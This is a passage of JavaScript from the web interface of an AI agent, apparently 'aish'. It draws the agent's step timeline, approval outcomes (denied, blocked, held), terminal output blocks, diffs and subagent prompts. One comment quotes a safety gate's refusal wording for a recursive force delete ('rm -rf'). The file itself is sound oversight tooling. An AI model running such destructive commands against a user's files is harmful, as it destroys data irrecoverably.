  const target = t.heldRows && t.heldRows.get(step.replaces);
  if (!target) {
    // The held row is not in this card — a partial replay, or a log whose head
    // the first paint did not reach. A control that navigates nowhere reads as
    // broken (L7), so the fact is still stated and only the offer is dropped.
    const flat = document.createElement("span");
    flat.className = "step-after-held";
    flat.textContent = label;
    return flat;
  }
  const jump = document.createElement("button");
  jump.type = "button";
  jump.className = "step-after-held";
  const text = document.createElement("span");
  text.textContent = label;
  const chev = document.createElement("span");
  chev.className = "step-after-held-chev";
  chev.textContent = "›";
  jump.append(text, chev);
  jump.onclick = (e) => { if (e && e.stopPropagation) e.stopPropagation(); revealStep(target); };
  return jump;
}

// Bring a row that is already in this card into view, and say WHICH one.
// `block: "nearest"` means a row already on screen does not move at all: this
// is a hop of a few rows inside one card, not the long animated jump
// [STEP-SCREEN] rules out, and the flash is what answers "which of these did
// it land on".
function revealStep(row) {
  if (row.scrollIntoView) row.scrollIntoView({ block: "nearest", inline: "nearest" });
  row.classList.add("step-flash");
  setTimeout(() => row.classList.remove("step-flash"), STEP_FLASH_MS);
}

function toolFinish(t, step) {
  accountStepTime(t, step.secs);
  const meta = TOOL_META[step.name] || [step.name, "dot", "--dim"];
  const denied = step.decision === "denied" || step.decision === "blocked" || step.decision === "rejected";
  // Approve + comment holds the action for adjustment (#81): it did not run,
  // so it renders in the same "not executed" style as a denial, but amber and
  // labelled "Held" — it is a pause, not a failure.
  const held = step.decision === "held";
  const notRun = denied || held;
  let ref = t.pending && t.pending.name === step.name ? t.pending : null;
  if (!ref) {
    // No matching start (e.g. replay ordering): synthesize a completed row.
    t.started += 1;
    ref = traceRow(t, "", meta[0], step.name === "run_command" ? "" : step.summary);
    knowledgeTag(ref, step.name);
    if (step.name === "run_command" && step.command) {
      const cmd = document.createElement("div");
      cmd.className = "step-cmd mono";
      cmd.textContent = step.command;
      ref.main.appendChild(cmd);
    }
  }
  clearStepTimer(t, ref);
  stampCallRow(ref, step);
  t.pending = null;
  const runIdx = t.running.findIndex((r) => r.name === step.name);
  if (runIdx !== -1) t.running.splice(runIdx, 1);
  ref.row.classList.remove("running", "active-step");
  // finalize badge icon
  const iconName = held ? "command" : denied ? "denied" : step.name === "run_command" ? "command"
    : !step.ok ? "denied" : meta[1];
  const color = held ? "var(--orange)" : denied || !step.ok ? "var(--red)" : `var(${meta[2]})`;
  ref.badge.innerHTML = traceSvg(iconName, color);
  // status tag on the title
  const tag = document.createElement("span");
  tag.className = "step-tag " + (held ? "held" : denied || !step.ok ? "bad" : "ok");
  tag.textContent = held ? "Held — adjust"
    : denied ? (step.decision === "blocked" ? "Blocked" : "Denied")
    : !step.ok ? "Error"
    : step.name === "run_command" ? `${ref.manual ? "Approved" : "Auto-approved"} · ${fmtSecs(step.secs)}`
    : fmtSecs(step.secs);
  ref.titleEl.appendChild(tag);
  // Where this row came from (#323). Onto the TITLE, not the row body: the
  // body already holds the terminal block that command_start drew, so an
  // append lands the provenance of the action UNDER its output, arbitrarily
  // far from the row it is about. `.step-title` wraps, so it takes its own
  // line under the title on a phone and sits beside the tag when there is room.
  const after = heldJoin(t, step);
  if (after) ref.titleEl.appendChild(after);
  // …and, if this row IS a hold, the row a later one may point back at.
  if (held && step.call) t.heldRows.set(step.call, ref.row);
  // The user's approval note, shown back on the step (#3), clamped when long.
  // Not gated on the step name: since #323 every gate that refused or held
  // because of a sentence he typed carries it here, not just the writes.
  if (step.comment) ref.main.appendChild(clampNote(step.comment));
  if (notRun) {
    // A denied/blocked/held command never runs, so no terminal block is built
    // — show the command struck-through here with the reason it was skipped.
    if (step.name === "run_command" && step.command && !ref.row.querySelector(".step-cmd")) {
      const cmd = document.createElement("div");
      cmd.className = "step-cmd mono struck";
      cmd.textContent = step.command;
      ref.main.appendChild(cmd);
    }
    // A denied write/edit never reached disk — the diff shown on the approval
    // card was NOT applied. Say so plainly, mirroring the struck command above
    // so the timeline doesn't read the change as written (#67).
    if (step.name === "write_file" || step.name === "edit_file") {
      const skipped = document.createElement("span");
      skipped.className = "step-sub";
      skipped.textContent = "Change not applied";
      ref.main.appendChild(skipped);
    }
    // The reason, out of a log written BEFORE #323 — #5, #12. Back then
    // `output` meant what the command PRINTED on an approved step and what the
    // owner TYPED on a denied one, and from here the two are indistinguishable:
    // these logs also hold gate wording in this key ("rm -rf: recursive force
    // delete is unrecoverable"). So it keeps the neutral machine voice rather
    // than being promoted into his; a sentence attributed to the wrong speaker
    // is the defect #323 exists to end, not a cosmetic one.
    //
    // Since #323 his words arrive in `comment` — drawn above, in his voice —
    // and this key is empty on those rows, so nothing is drawn here at all.
    // Guarded on `comment` rather than on the empty string so a log carrying
    // both can never say it twice.
    if (step.output && !step.comment) {
      const why = document.createElement("span");
      why.className = "step-sub";
      why.textContent = step.output;
      ref.main.appendChild(why);
    }
  }
  // The diff of a file edit, shown inline in the timeline (#55): what was
  // written for an applied edit, or (dimmed, under "Change not applied") what
  // was proposed for a denied/held one. Reuses the approval card's renderer so
  // the styling matches, and works identically live and on cold replay since
  // the step carries the same diff the card computed.
  if ((step.name === "write_file" || step.name === "edit_file") && step.diff) {
    const d = renderDiff(step.diff);
    d.classList.add("step-diff");
    if (notRun) d.classList.add("not-applied");
    ref.main.appendChild(d);
  }
  // An executed run_command's output lives in the terminal block that
  // command_start/command_end drew and finalized — live AND on cold replay,
  // where reconstruct_events replays the same framing events. So there is
  // nothing to render here, and no framing-less fallback path to diverge.
  // error detail for a failed non-run_command tool (#18)
  if (!step.ok && step.error && step.name !== "run_command") {
    const errWrap = document.createElement("div");
    errWrap.className = "step-output";
    ref.main.appendChild(errWrap);
    renderErrorBox(errWrap, step.error);
  }
  if (step.subagent) ref.main.appendChild(subagentDetail(step.subagent));
  // Last on the row, because it is the biggest thing on it and everything above
  // is what the step SAYS about itself. Pure function of the step, so a chat
  // redrawn from its log shows the same picture the live turn did (L2).
  const frame = traceFrame(step);
  if (frame) ref.main.appendChild(frame);
  updateTraceHead(t);
}

// [SUBAGENT-STEP-START]
// A subagent's row (docs/subagents.md): the prompt aish sent, verbatim — the
// ONLY thing of the chat the subagent saw — and aish's own envelope of what it
// observed; its short description is the row's summary. Both are keys on the
// `tool` step, so live and replay draw the same thing (L2). Text only, never
// markup: the prompt is the acting model's words and the envelope quotes paths
// the subagent chose. The subagent's report is NOT drawn here; the answer
// relays it, and the step screen has it whole.
function subagentDetail(sub) {
  const wrap = document.createElement("div");
  wrap.className = "step-subagent";
  const part = (label, text) => {
    if (!text) return;
    const head = document.createElement("span");
    head.className = "step-sub step-subagent-head";
    head.textContent = label;
    const body = document.createElement("pre");
    body.className = "step-subagent-text mono";
    body.textContent = text;
    wrap.append(head, body);
  };
  part("Prompt it was given", sub.prompt);
  part("What aish observed", sub.envelope);
  return wrap;
}
// [SUBAGENT-STEP-END]

const WRAP_SVG = '<svg viewBox="0 0 24 24"><path d="M4 6.5h16M4 12h12a3.25 3.25 0 0 1 0 6.5h-2.5m0 0 2.2-2.2m-2.2 2.2 2.2 2.2M4 18.5h5.5" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"/></svg>';

// The collapsible command-output box: header (label · wrap · copy), a scrolling
// body, and a "Show full output · N lines" expander when it's tall.
function outBox(errorMode) {
  const box = document.createElement("div");
  box.className = "out-box" + (errorMode ? " error" : "");
  box.innerHTML =
    `<div class="out-head"><span class="out-label">${errorMode ? "error" : "output"}</span>` +
    `<div class="out-actions"><button type="button" class="out-wrap" title="Wrap lines">${WRAP_SVG}</button></div></div>` +
    `<div class="out-scroll"><div class="out-body mono"></div><div class="out-fade"></div></div>` +
    `<button type="button" class="out-expand" hidden></button>`;
  const body = box.querySelector(".out-body");
  box.querySelector(".out-wrap").onclick = () => box.classList.toggle("wrap-on");
  box.querySelector(".out-actions").prepend(copyChip(() => body.textContent, "copy output"));
  const scroll = box.querySelector(".out-scroll");
  box.querySelector(".out-expand").onclick = () => {
    box.classList.toggle("expanded"); labelExpand(box);
    requestAnimationFrame(() => updateScrollHints(scroll));
  };
  scroll.addEventListener("scroll", () => updateScrollHints(scroll));
  return box;
}

function outLines(box) {
  return (box.querySelector(".out-body").textContent.match(/\n/g) || []).length + 1;
}
function labelExpand(box) {
  box.querySelector(".out-expand").textContent =
    box.classList.contains("expanded") ? "Collapse output" : `Show full output · ${outLines(box)} lines`;
}
function finalizeOutBox(box, label) {
  if (label) box.querySelector(".out-label").textContent = label;
  if (outLines(box) > 6) { box.classList.add("collapsible"); box.querySelector(".out-expand").hidden = false; labelExpand(box); }
  requestAnimationFrame(() => updateScrollHints(box.querySelector(".out-scroll")));
}

// Peel a trailing "[exit code: N]" into the header label.
// A run_command approval note on the finished step: clamp long / multi-line
// text to a few lines with a Show more/less toggle, mirroring the output box's
// graceful handling instead of ellipsizing to a single line.
function clampNote(text) {
  const wrap = document.createElement("div");
  wrap.className = "step-note-wrap";
  const note = document.createElement("span");
  note.className = "step-sub step-note";
  // ATTRIBUTED, for the same reason the approval card's reason block says
  // "aish says": a trace row is aish's account of its own step, so an
  // unlabelled quote in the same dim italic as the machine sub-lines beside it
  // (a skipped frame's reason is italic too) reads as aish quoting itself —
  // which is the styling this issue was reported about. Earned rather than
  // assumed: `comment` is DEFINED as the sentence the owner typed on the
  // approval card, and no path writes anything else into it (trace contract
  // 3.4). A gate's own wording travels in other keys and is drawn in the
  // machine voice.
  const who = document.createElement("span");
  who.className = "step-note-who";
  who.textContent = "you said";
  note.append(who, document.createTextNode(`“${text}”`));
  wrap.appendChild(note);
  const more = document.createElement("button");
  more.type = "button";
  more.className = "note-more";
  more.textContent = "Show more";
  more.hidden = true;
  more.onclick = () => {
    const expanded = wrap.classList.toggle("expanded");
    more.textContent = expanded ? "Show less" : "Show more";
  };
  wrap.appendChild(more);
  requestAnimationFrame(() => {
    if (note.scrollHeight - note.clientHeight > 4) more.hidden = false;
  });
  return wrap;
}

function renderErrorBox(container, text) {
  container.replaceChildren();
  const box = outBox(true);
  box.querySelector(".out-body").appendChild(ansiFragment(text));
  container.appendChild(box);
  finalizeOutBox(box, "error");
}

// ---- terminal block (run_command) ---------------------------------------
// A single black terminal panel per executed command: a pinned prompt line
// (dir$ command), a rule, the ANSI output (capped with a "Show all" expander
// once tall), a rule, and a pinned exit-code line. command_start builds it,
// stream events fill the output live, command_end sets the exit label. The
// framing events are recorded, so a session replay reconstructs it identically.

const TERM_OUTPUT_CAP_VH = 40;

// Live DOM cap (issue #109): a command with tens of thousands of output lines
// would append one node + reflow per line, freezing the tab. Keep only the last
// N lines in the live terminal block; the full (truncated) result still arrives
// on the tool step. Each line is wrapped in its own `.tol` span so lines are
// cheap to count and trim regardless of the ANSI nodes inside them.
const TERM_LIVE_LINE_CAP = 800;

// The prompt-line directory, Starship [directory]-style: keep the last
// DIR_SEGMENTS path segments, prefixed with "…/" when anything was truncated
// (repo root is not special — truncate_to_repo=false). Home is shown as ~.
const DIR_SEGMENTS = 4;
function promptDir(cwd) {
  let p = (cwd || "").replace(/\/+$/, "");
  if (!p) return "/";
  if (homeDir && p === homeDir) return "~";
  if (homeDir && p.startsWith(homeDir + "/")) p = "~" + p.slice(homeDir.length);
  if (p === "/" || p === "~") return p;
  const home = p.startsWith("~");
  const segs = p.split("/").filter(Boolean);
  if (segs.length <= DIR_SEGMENTS) return home ? segs.join("/") : "/" + segs.join("/");
  return "…/" + segs.slice(-DIR_SEGMENTS).join("/");
}

function termRule(cls) {
  const r = document.createElement("div");
  r.className = "term-rule " + cls;
  return r;
}

// A wrap toggle for a terminal zone: highlights while that zone is wrapped.
// `on` is the zone's default wrap state (command wraps by default, output
// doesn't), so the button's lit state always matches what the eye sees.
// Toggling wrap reflows the output height, so anchor `anchorSel`'s top to the
// same viewport position afterward — the content you were looking at stays put
// instead of jumping — and re-measure the cap for the new line count.
function termWrapBtn(block, anchorSel, toggle, on) {
  const b = document.createElement("button");
  b.type = "button";
  b.className = "term-tool term-wrap" + (on ? " on" : "");
  b.title = "Wrap lines";
  b.innerHTML = WRAP_SVG;
  b.onclick = () => {
    const anchor = block.querySelector(anchorSel);
    const before = anchor ? anchor.getBoundingClientRect().top : 0;
    b.classList.toggle("on");
    toggle();
    recomputeTermCap(block);
    if (anchor) messagesEl.scrollTop += anchor.getBoundingClientRect().top - before;
  };
  return b;
}

// The global top-bar wrap toggle overrides every command block: force each
// block's output wrap (and its button's lit state) to the global value, then
// re-cap for the new line count. New blocks seed from the same global value at
// build time; a per-block toggle diverges until the next global change.
function syncTermWrap(on) {
  for (const block of document.querySelectorAll(".term-block")) {
    block.classList.toggle("term-owrap", on);
    const btn = block.querySelector(".term-out-wrap .term-wrap");
    if (btn) btn.classList.toggle("on", on);
    recomputeTermCap(block);
  }
}

// The global top-bar wrap toggle also overrides every diff card: force each
// diff's soft-wrap and its button's lit state to the global value. New diffs
// seed from the same global value at build time; a per-card toggle diverges
// until the next global change (same contract as syncTermWrap).
function syncDiffWrap(on) {
  for (const diff of document.querySelectorAll(".diff")) {
    diff.classList.toggle("diff-soft", on);
    const btn = diff.parentElement && diff.parentElement.querySelector(".diff-wrap-btn");
    if (btn) btn.classList.toggle("on", on);
  }
}

// (Re)decide whether the output needs the "Show all" cap for its current
// height — used at command_end and after a wrap toggle changes the line count.
function recomputeTermCap(block) {
  if (block.classList.contains("expanded")) return;
  const out = block.querySelector(".term-out");
  const hasOutput = out.textContent.trim() !== "";
  const cap = (window.innerHeight * TERM_OUTPUT_CAP_VH) / 100;
  block.classList.toggle("capped", hasOutput && out.scrollHeight > cap + 12);
}

function buildTermBlock(cwd, command) {
  const block = document.createElement("div");
  block.className = "term-block running";

  // The prompt line scrolls horizontally in nowrap mode; its tools live on the
  // non-scrolling wrapper so they stay pinned top-right instead of sliding away.
  const promptWrap = document.createElement("div");
  promptWrap.className = "term-prompt-wrap";
  const prompt = document.createElement("div");
  prompt.className = "term-prompt mono";
  const dir = document.createElement("span");
  dir.className = "term-dir";
  dir.textContent = promptDir(cwd);
  dir.title = cwd || "";
  const dollar = document.createElement("span");
  dollar.className = "term-dollar";
  dollar.textContent = "$";
  const cmd = document.createElement("span");
  cmd.className = "term-cmd";
  cmd.textContent = command || "";
  prompt.append(dir, dollar, cmd);
  // Command tools: copy grabs the COMMAND only (no dir/$ prompt); wrap toggles
  // the prompt line between wrapping and single-line horizontal scroll.
  const cmdTools = document.createElement("div");
  cmdTools.className = "term-tools";
  cmdTools.append(
    termWrapBtn(block, ".term-prompt", () => block.classList.toggle("term-cnowrap"), true),
    copyChip(() => cmd.textContent, "copy command"),
  );
  promptWrap.append(prompt, cmdTools);

  const outWrap = document.createElement("div");
  outWrap.className = "term-out-wrap";
  const out = document.createElement("div");
  out.className = "term-out mono";
  const fade = document.createElement("div");
  fade.className = "term-fade";
  // Output tools: copy grabs the OUTPUT only (the two rules reinforce that the
  // prompt line and exit code aren't part of it); wrap soft-wraps the output.
  // Seed the wrap state from the global top-bar wrap preference, but the
  // per-block toggle then owns it independently (the term block ignores the
  // global body.wrap so this button can always override it).
  const outWrapped = document.body.classList.contains("wrap");
  if (outWrapped) block.classList.add("term-owrap");
  const outTools = document.createElement("div");
  outTools.className = "term-tools";
  outTools.append(
    termWrapBtn(block, ".term-out", () => block.classList.toggle("term-owrap"), outWrapped),
    copyChip(() => out.textContent, "copy output"),
  );
  outWrap.append(outTools, out, fade);

  const showall = document.createElement("button");
  showall.type = "button";
  showall.className = "term-showall";
  showall.textContent = "Show all output";
  showall.onclick = () => {
    const on = block.classList.toggle("expanded");
    showall.textContent = on ? "Show less" : "Show all output";
  };

  const exit = document.createElement("div");
  exit.className = "term-exit mono";
  const label = document.createElement("span");
  label.className = "term-exit-label";
  label.innerHTML = SPINNER + '<span class="term-exit-cap">running</span>';
  exit.appendChild(label);

  block.append(promptWrap, termRule("term-rule-top"), outWrap, showall,
    termRule("term-rule-bot"), exit);
  return block;
}

// A user-typed ! command runs directly (not model work), so its terminal block
// renders inline in the transcript rather than inside the activity trace. This
// holds that standalone block while its output streams (#51 follow-up).
let userCmdBlock = null;

function onCommandStart(event) {
  const block = buildTermBlock(event.cwd, event.command);
  if (event.user) {
    // Direct user command: stand it in the main chat, no trace wrapper, and
    // expanded by default — the user ran it and wants to see the whole outcome
    // to decide what's next, not a capped "Show all output" preview.
    block.classList.add("expanded");
    messagesEl.appendChild(block);
    userCmdBlock = block;
    scrollToEnd();
    return;
  }
  const t = ensureTrace();
  const pending = t.pending && t.pending.name === "run_command" ? t.pending : null;
  if (pending) {
    pending.main.appendChild(block);
    pending.term = block;
  } else {
    // No matching run_command row (unusual replay ordering): synthesize one.
    const ref = traceRow(t, traceSvg("command", "var(--green)"), "run_command", "");
    ref.main.appendChild(block);
    t.pending = { ...ref, name: "run_command", term: block };
  }
  scrollToEnd();
  pinTrace(t);
}

function onCommandEnd(event) {
  const block = userCmdBlock || (currentTrace && currentTrace.pending && currentTrace.pending.term);
  if (block) finalizeTermBlock(block, event);
  userCmdBlock = null;
}

function finalizeTermBlock(block, event) {
  block.classList.remove("running");
  const out = block.querySelector(".term-out");
  const hasOutput = out.textContent.trim() !== "";
  if (!hasOutput) block.classList.add("no-output"); // collapse the middle zone

  // A dim uppercase caption + a colored value, so the status line never reads
  // like part of the command (the old bare "exit 0" did). ok/bad color the
  // value only.
  const label = block.querySelector(".term-exit-label");
  let cls, cap, val;
  if (event.status === "detached") {
    cls = "detached"; cap = "job"; val = event.job ? `pid ${event.job}` : "detached";
  } else if (event.status === "interrupted") {
    cls = "bad"; cap = "status"; val = "interrupted";
  } else if (typeof event.exit_code === "number") {
    cls = event.exit_code === 0 ? "ok" : "bad"; cap = "exit code"; val = String(event.exit_code);
  } else {
    cls = "bad"; cap = "status"; val = "error"; // e.g. the command never started
  }
  label.className = "term-exit-label";
  label.replaceChildren();
  const capEl = document.createElement("span");
  capEl.className = "term-exit-cap";
  capEl.textContent = cap;
  const valEl = document.createElement("span");
  valEl.className = "term-exit-val " + cls;
  valEl.textContent = val;
  label.append(capEl, valEl);

  // Cap tall output with a "Show all" expander instead of an inner scroll
  // region — expanding flows into the page's own scroll (iOS-safe). Measured
  // synchronously here, not in a rAF: command_end is processed just before the
  // turn's "done" collapses the trace (display:none), which would zero out
  // scrollHeight and defeat the check.
  recomputeTermCap(block);
}

function traceStream(text) {
  // While a run_command is live, its output streams into the terminal block
  // command_start built — the standalone user-command block if one is live,
  // else the model's trace block; otherwise (no active block) it renders inline.
  const term = userCmdBlock || (currentTrace && currentTrace.pending && currentTrace.pending.term);
  if (term) {
    appendTermLines(term.querySelector(".term-out"), text);
    term.classList.add("has-output");
    // Coalesce scroll+pin to one per frame (issue #109): N stream events in a
    // single tick otherwise trigger N layout reflows.
    scheduleStreamRender(currentTrace);
    return;
  }
  addStreamLine(text);
}

// Append output to a terminal block, one `.tol` span per line, and enforce the
// live DOM cap. The backend coalesces lines, so `text` may carry several joined
// by '\n' (cold replay hands the whole truncated output as one chunk) — split
// so trimming stays line-accurate either way.
function appendTermLines(body, text) {
  for (const line of text.split("\n")) {
    if (body.childNodes.length) body.appendChild(document.createTextNode("\n"));
    const tol = document.createElement("span");
    tol.className = "tol";
    tol.appendChild(ansiFragment(line));
    body.appendChild(tol);
  }
  capTermLines(body);
}

function capTermLines(body) {
  const lines = body.querySelectorAll(".tol");
  const excess = lines.length - TERM_LIVE_LINE_CAP;
  if (excess <= 0) return;
  for (let i = 0; i < excess; i++) {
    const tol = lines[i];
    const nl = tol.nextSibling; // the "\n" text node that separated it
    tol.remove();
    if (nl && nl.nodeType === 3 && nl.textContent === "\n") nl.remove();
  }
  // One muted marker so the user knows output was dropped (the full truncated
  // result is on the tool step below). Prepended once, then kept at the top.
  if (!body.querySelector(".term-trim-note")) {
    const note = document.createElement("span");
    note.className = "term-trim-note a-dim";
    note.textContent = "… earlier output trimmed (see full result below) …";
    body.insertBefore(document.createTextNode("\n"), body.firstChild);
    body.insertBefore(note, body.firstChild);
  }
}

// One scroll + pin per animation frame no matter how many stream events land in
// the frame; slow output still autoscrolls (a lone event schedules its own rAF).
let streamRenderTrace = null;
let streamRenderScheduled = false;
function scheduleStreamRender(trace) {
  if (trace) streamRenderTrace = trace;
  if (streamRenderScheduled) return;
  streamRenderScheduled = true;
  requestAnimationFrame(() => {
    streamRenderScheduled = false;
    const trace = streamRenderTrace;
    streamRenderTrace = null;
    scrollToEnd();
    if (trace) pinTrace(trace);
  });
}

function mmss(sec) {
  const m = Math.floor(sec / 60);
  return `${m}:${String(sec % 60).padStart(2, "0")}`;
}

// [TRACE-STATUS-START]
// The live header's one-liner: what is happening RIGHT NOW, so a collapsed
// trace still tells the story. Pure derivation over the data the step handlers
// stash on `t` — all display strings are built here and nowhere else.
const TOOL_STATUS = {
  run_command: (r) => "Running: " + (r.command || r.summary || "a command"),
  read_file: (r) => "Reading " + (r.summary || "a file"),
  write_file: (r) => "Writing " + (r.summary || "a file"),
  edit_file: (r) => "Editing " + (r.summary || "a file"),
  read_url: (r) => "Reading " + (r.summary || "a page"),
  web_search: (r) => "Searching: " + (r.summary || "…"),
  read_docs: (r) => "Reading docs: " + (r.summary || "…"),
  read_skill: (r) => "Reading skill: " + (r.summary || "…"),
  recall: (r) => "Recalling: " + (r.summary || "…"),
  remember: (r) => "Saving to memory: " + (r.summary || "…"),
  create_skill: (r) => "Saving skill: " + (r.summary || "…"),
  create_tool: () => "Creating a tool",
  import_skill: (r) => "Importing skill: " + (r.summary || "…"),
  agent: (r) => "A subagent is working: " + (r.summary || "…"),
};

function toolStatusLine(r) {
  const build = TOOL_STATUS[r.name];
  if (build) return build(r);
  return "Running " + r.name + (r.summary ? ": " + r.summary : "");
}

// The verifier's phase word (aish/verifier.py STATUS_LABEL, the same string,
// pinned by tests/test_verifier.py). It runs while the answer turn's thinking row
// is still open, so it ranks above the gist and "Thinking…" that row would show.
const VERIFIER_STATUS_LABEL = "checking the answer against what was read";

function traceStatusLine(t) {
  if (t.stopping) return "Stopping…";
  if (t.waitingApproval) return "Waiting for approval…";
  if (t.answering) return "Answering…";
  if (t.liveLabel === VERIFIER_STATUS_LABEL) return "Checking the answer against what was read…";
  if (t.running.length) {
    // Model words describe the whole turn; without them, name the newest
    // in-flight tool (read-only tools run in parallel — count the rest).
    const words = t.turnSay || t.turnGist;
    const line = words || toolStatusLine(t.running[t.running.length - 1]);
    const more = t.running.length - 1;
    return more > 0 ? `${line} · +${more} more` : line;
  }
  // The gist IS the status — no "Thinking:" label; the purple spinner and
  // the timeline row already say what phase this is.
  if (t.liveGist) return t.liveGist;
  if (t.thinkingRow) return "Thinking…";
  // The agent's own phase word from the status channel ("wrapping up"): live
  // and unrecorded, so it ranks under everything the log carries and above the
  // previous turn's words, which it postdates. The bottom status line used to
  // show it (#398).
  if (t.liveLabel) return t.liveLabel[0].toUpperCase() + t.liveLabel.slice(1) + "…";
  if (t.turnSay || t.turnGist) return t.turnSay || t.turnGist;
  return "Working…";
}
// [TRACE-STATUS-END]

function updateTraceHead(t) {
  const title = t.el.querySelector(".trace-title");
  const sub = t.el.querySelector(".trace-sub");
  const live = t.el.classList.contains("live");
  // Tokens ride the sub line, not a separate right-side chip — the status
  // line needs the full header width (a web-search query ellipsizes late,
  // not at a chip-squeezed midpoint).
  const parts = [];
  if (t.tokensIn) parts.push("↑" + fmtTokens(t.tokensIn));
  // What the finished calls cost plus what the running one has streamed so far
  // (status channel, cleared when the call ends and its usage lands) — so the
  // count climbs while the model writes, and settles on the recorded figure.
  const out = t.tokensOut + (t.liveTokens || 0);
  if (out) parts.push("↓" + fmtTokens(out));
  const tok = parts.join(" ");
  if (live) {
    title.textContent = traceStatusLine(t);
    const elapsed = Math.floor((Date.now() - t.startedAt) / 1000);
    // No step count while live — what is happening matters, not how many
    // steps it took so far.
    sub.textContent = mmss(elapsed) + (tok ? ` · ${tok}` : "");
    if (t.activeStartedAt) {
      const st = t.body.querySelector(".step.active-step .step-timer");
      if (st) st.textContent = `${Math.floor((Date.now() - t.activeStartedAt) / 1000)}s`;
    }
  } else if (!t.started) {
    // A turn that ran nothing: "Worked for 0.0s · 0 steps" reads as a broken
    // card. It answered, and its record is still worth opening — unless it
    // ended in an error before any step (model unavailable, a moved log):
    // the card exists from the `user` event (#398), so that turn now HAS a
    // card, and "Answered" under a red mark would be a claim about an answer
    // nobody saw.
    title.textContent = t.errored ? "Failed" : "Answered";
    sub.textContent = tok;
  } else {
    title.textContent = `Worked for ${fmtSecs(t.secs)}`;
    sub.textContent = `${t.started} step${t.started === 1 ? "" : "s"}` + (tok ? ` · ${tok}` : "");
  }
}

// The answer streamed into this (formerly "Thinking…") row — finalize it as a
// permanent "Answered" step instead of dropping the live row, so the last step
// on the timeline reflects that the reply landed.
function finalizeAnswerRow(t, ref, secs) {
  clearStepTimer(t, ref);
  ref.row.classList.remove("running", "active-step");
  ref.row.classList.add("step-answer"); // the last model call, for the inspector (#352)
  ref.badge.innerHTML = traceSvg("check", "var(--green)");
  ref.titleEl.textContent =
    typeof secs === "number" ? `Answered in ${fmtSecs(secs)}` : "Answered";
}

// [TRACE-CLOSE-START]
// …and it ends HERE, whatever ends it: a finished turn, an error, a stop, or the
// replay that replaced the transcript it was drawn into (resetLiveTurn calls
// this rather than nulling the variable, so the interval timer and every
// still-spinning row are finalized on every one of those paths).
function finishTrace(errored, emptyEnding) {
  if (!currentTrace) return;
  const t = currentTrace;
  t.errored = Boolean(errored); // the finished head reads it ([TRACE-STATUS])
  if (t.timer) { clearInterval(t.timer); t.timer = null; }
  releasePinnedTrace(t); // stops pinning, and gives the arrow its base offset back
  if (t.thinkingRow) {
    if (t.thinkingRow.isAnswer) finalizeAnswerRow(t, t.thinkingRow);
    else retireThinkingRow(t, t.thinkingRow); // its failed attempts stay (#374)
    t.thinkingRow = null;
  }
  t.pending = null;
  t.activeStartedAt = null;
  currentTrace = null;
  lastFinishedTrace = t;
  // Finalize any step still spinning — a tool cut off by a server restart
  // mid-run (the "co to czarna dziura?" deploy bug) leaves a running row with
  // no finish event; a closed trace must never keep a perpetual spinner.
  t.body.querySelectorAll(".step.running").forEach((row) => {
    row.classList.remove("running", "active-step");
    const badge = row.querySelector(".step-badge");
    if (badge) badge.innerHTML = traceSvg("denied", "var(--dim)");
    const timer = row.querySelector(".step-timer");
    if (timer) timer.remove();
    const main = row.querySelector(".step-main");
    if (main && !main.querySelector(".step-interrupted")) {
      const note = document.createElement("span");
      note.className = "step-sub step-interrupted";
      note.textContent = "interrupted";
      main.appendChild(note);
    }
  });
  // A pure-answer turn leaves no steps. The box used to be dropped entirely
  // unless it carried token usage (#84) — but the box is now also the door to
  // the turn's full record (#243), and a turn that answered without running
  // anything is exactly the one worth asking about ("why did it just answer?").
  // So it is kept whenever there is a turn to open; with no id there is nothing
  // to open and the old removal stands. It is also dropped when the turn ENDED
  // WITH NOTHING (`emptyEnding`): a `done` carrying no answer and naming no
  // record — the closing replay synthesizes for a turn cut off before its
  // first trace record — or a `stopped` reconcile, where the server says
  // nothing is running and this view saw no step, no usage and no answer. A
  // card exists from the `user` event now (#398), and keeping one there would
  // title it "Answered" for an answer nobody saw; hot and cold alike, since
  // the same `done` reaches both.
  const drewNothing = !t.body.querySelector(".step") && !t.tokensIn && !t.tokensOut;
  if (drewNothing && (!t.turnId || emptyEnding)) {
    t.el.remove();
    return;
  }
  // The card is the door to the turn's record (#243, #352): the Full record
  // row, and every row that is a step of it. Here and nowhere else, so hot and
  // cold agree (L2).
  t.finished = true;
  if (t.turnId) traceInspector(t);
  t.el.classList.remove("live", "stopping");
  t.el.classList.remove("open"); // collapse to the summary; tap to expand
  t.el.querySelector(".trace-status").innerHTML = errored
    ? traceSvg("denied", "var(--red)")
    : traceSvg("check", "var(--green)");
  updateTraceHead(t);
}

// ---- the inspector on a finished card (#352) ----------------------------------
// Rows are the entry point. On a FINISHED card every row that is a step of the
// record — a tool call, a model call, a between-round event — expands in place
// to a short summary of its panes with sizes, and each line opens the step
// screen on that pane. A "worth a look" strip at the top of the card lists the
// reader's notes, each landing on the cited step and pane. All of it is added
// HERE, from finishTrace, because that is the one function both the live path
// and cold replay reach — adding it from the `done` handler would miss every
// replayed card and still pass the node checks (L2).
//
// The dossier is fetched ON THE FIRST TAP, once per card, never at finish: a
// replay finishes every card on screen, and a fetch per card would pull a
// hundred documents of hundreds of KB each on every reconnect.
//
// Rows are joined to steps by what the step wrote on them: a tool row carries
// its `call` id (`c<call>`), a thinking row is the model call the tool rows
// under it are stamped with (`m<k>`) — counted only where a log stamped
// nothing — and the between-round rows are counted per kind in card order,
// which is the file order the dossier walks. The answer row is the last model
// call (`m:last`), resolved when the record arrives.
function traceInspector(t) {
  // No "Full record" door any more (owner, 2026-09-04): every step row opens
  // the detail in one tap, so the door was redundant. `/explain <ref>` remains
  // the by-id entry (openExplain) for a turn off the bounded first paint.
  // Name each row's step, for the delegated tap. A recorded id (the tool row's
  // stamp) beats a counted position.
  const rows = [...t.body.querySelectorAll(".step")];
  const ids = inspectKeys(rows);
  rows.forEach((row, i) => {
    if (!ids[i]) return;
    row.dataset.inspect = ids[i];
    row.classList.add("inspectable");
  });
}


function inspectEl(tag, cls, text) {
  const node = document.createElement(tag);
  if (cls) node.className = cls;
  if (text !== undefined && text !== null) node.textContent = String(text);
  return node;
}

function inspectKeys(rows) {
  const ids = rows.map(() => null);
  const counters = {};
  const next = (kind) => { counters[kind] = (counters[kind] || 0) + 1; return counters[kind]; };
  let pendingThink = -1;
  let thinkCount = 0;
  rows.forEach((row, i) => {
    const cl = row.classList;
    const d = row.dataset || {};
    if (d.call) {
      ids[i] = `c${d.call}`;
      // The stamp on a tool row (#352's agent half) names the thinking row
      // above it better than counting can: a recorded id beats a position.
